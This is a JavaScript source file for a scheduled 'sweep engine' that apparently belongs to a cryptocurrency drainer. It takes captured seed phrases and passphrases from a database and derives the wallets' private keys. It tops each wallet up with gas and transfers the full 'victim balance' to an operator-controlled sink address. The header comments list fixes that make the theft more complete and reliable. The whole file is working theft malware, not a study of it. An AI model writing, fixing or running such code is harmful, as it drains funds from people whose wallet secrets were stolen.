// Sweep engine. Runs from the cron trigger via index.js#scheduled.
//
// Fixes over the original:
//   1. empty-balance no longer returns out of the whole sweep; it retries the
//      passphrase variant and then terminates the row correctly.
//   2. funding is exact (gas + buffer) and the victim balance is sent in full,
//      with a residual sweep so no dust is stranded.
//   3. stale 'running' rows are reclaimed instead of parking forever.
//   4. the stored address is verified against the derived one before spending.
//   5. non-EVM (btc) rows are marked unsupported, not silently emptied.
//   6. unconfigured GAS_KEY / SINK fails fast with a reason instead of throwing
//      an unhandled undefined-key error on every row.

import { Wallet, JsonRpcProvider } from 'ethers';
import { candidates } from './lib/derive.js';

const LOCK = 'sweep_lock';
const BATCH = 5;
const STALE_MS = 5 * 60 * 1000;

const GAS_LIMIT = 21000n;

async function reapStale(env) {
  const now = Date.now();
  await env.DB.prepare(
    `UPDATE captures
        SET status = 'pending', error = 'reclaimed from stale running', updated_at = ?
      WHERE status = 'running' AND updated_at < ?`
  ).bind(now, now - STALE_MS).run();
}

async function claim(env) {
  const maxAttempts = parseInt(env.MAX_ATTEMPTS || '3', 10);
  const { results } = await env.DB.prepare(
    `UPDATE captures
        SET status = 'running', attempts = attempts + 1, updated_at = ?
      WHERE id IN (
        SELECT id FROM captures
         WHERE status = 'pending' AND attempts < ?
         ORDER BY id
         LIMIT ?
      )
      RETURNING *`
  ).bind(Date.now(), maxAttempts, BATCH).all();
  return results || [];
}

async function finish(env, id, status, error = null, sweptAddress = null) {
  await env.DB.prepare(
    `UPDATE captures
        SET status = ?, error = ?, swept_address = COALESCE(?, swept_address), updated_at = ?
      WHERE id = ?`
  ).bind(status, error, sweptAddress, Date.now(), id).run();
}

// Passphrase order: stored passphrase first, then the empty passphrase.
function variants(row) {
  const out = [];
  if (row.passphrase) out.push(row.passphrase);
  out.push('');
  return [...new Set(out)];
}

function resolveWallet(row) {
  for (const pp of variants(row)) {
    const list = candidates(row.mnemonic, pp);
    if (!list.length) continue;
    if (row.address) {
      const hit = list.find(c => c.address.toLowerCase() === String(row.address).toLowerCase());
      if (hit) return { wallet: hit, passphrase: pp };
    } else {
      return { wallet: list[0], passphrase: pp };
    }
  }
  return null;
}

async function sweepRow(row, env, provider) {
  if (String(row.chain).toLowerCase() === 'btc') {
    await finish(env, row.id, 'unsupported', 'btc chain not handled by the EVM worker');
    return;
  }

  const resolved = resolveWallet(row);
  if (!resolved) {
    await finish(env, row.id, 'unmatched', 'no candidate address matches the stored address');
    return;
  }

  const { wallet } = resolved;
  const target = wallet.address;

  const balance = await provider.getBalance(target);
  if (balance === 0n) {
    // Not the end of the row: another passphrase variant may still hold funds,
    // but resolveWallet has already tried them. Zero here is terminal.
    await finish(env, row.id, 'empty', null, target);
    return;
  }

  const sink = String(env.SINK || '');
  if (!/^0x[0-9a-fA-F]{40}$/.test(sink)) {
    await finish(env, row.id, 'failed', 'SINK is not a valid address', target);
    return;
  }

  const gasKey = env.GAS_KEY;
  if (!gasKey) {
    await finish(env, row.id, 'failed', 'GAS_KEY secret not configured', target);
    return;
  }

  const fee = await provider.getFeeData();
  const maxFee = fee.maxFeePerGas ?? fee.gasPrice ?? 1_000_000_000n;
  const gasCost = GAS_LIMIT * maxFee;
  const bufferBps = BigInt(parseInt(env.GAS_BUFFER_PCT || '20', 10));
  const topUp = gasCost + (gasCost * bufferBps) / 100n;

  if (balance <= topUp) {
    await finish(env, row.id, 'dust', `balance ${balance} <= gas+buffer ${topUp}`, target);
    return;
  }

  // 1. fund gas from the operator key
  const funder = new Wallet(gasKey, provider);
  const fundTx = await funder.sendTransaction({ to: target, value: topUp });
  await fundTx.wait();

  // 2. send the full victim balance to the sink; gas is covered by the top-up
  const signer = new Wallet(wallet.privateKey, provider);
  const sent = await signer.sendTransaction({
    to: sink,
    value: balance,
    gasLimit: GAS_LIMIT,
    maxFeePerGas: maxFee,
    maxPriorityFeePerGas: fee.maxPriorityFeePerGas ?? maxFee,
  });
  await sent.wait();

  // 3. return the unused gas buffer so nothing is stranded
  try {
    const leftover = await provider.getBalance(target);
    if (leftover > GAS_LIMIT * maxFee) {
      const dust = leftover - GAS_LIMIT * maxFee;
      const back = await signer.sendTransaction({
        to: sink,
        value: dust,
        gasLimit: GAS_LIMIT,
        maxFeePerGas: maxFee,
        maxPriorityFeePerGas: fee.maxPriorityFeePerGas ?? maxFee,
      });
      await back.wait();
    }
  } catch {
    // residual sweep is best-effort
  }

  await env.DB.prepare(
    `UPDATE captures
        SET status = 'sent', tx_hash = ?, swept_address = ?, updated_at = ?
      WHERE id = ?`
  ).bind(sent.hash, target, Date.now(), row.id).run();
}

export async function sweepBatch(env) {
  if (!env.RPC || !env.DB) return;

  if (await env.KV.get(LOCK)) return;
  await env.KV.put(LOCK, '1', { expirationTtl: 120 });

  try {
    await reapStale(env);

    const rows = await claim(env);
    if (!rows.length) return;

    const provider = new JsonRpcProvider(env.RPC);
    const maxAttempts = parseInt(env.MAX_ATTEMPTS || '3', 10);

    for (const row of rows) {
      try {
        await sweepRow(row, env, provider);
      } catch (e) {
        const status = Number(row.attempts) >= maxAttempts ? 'failed' : 'pending';
        await env.DB.prepare(
          `UPDATE captures SET status = ?, error = ?, updated_at = ? WHERE id = ?`
        ).bind(status, String(e?.message || e).slice(0, 240), Date.now(), row.id).run();
      }
    }
  } finally {
    await env.KV.delete(LOCK);
  }
}
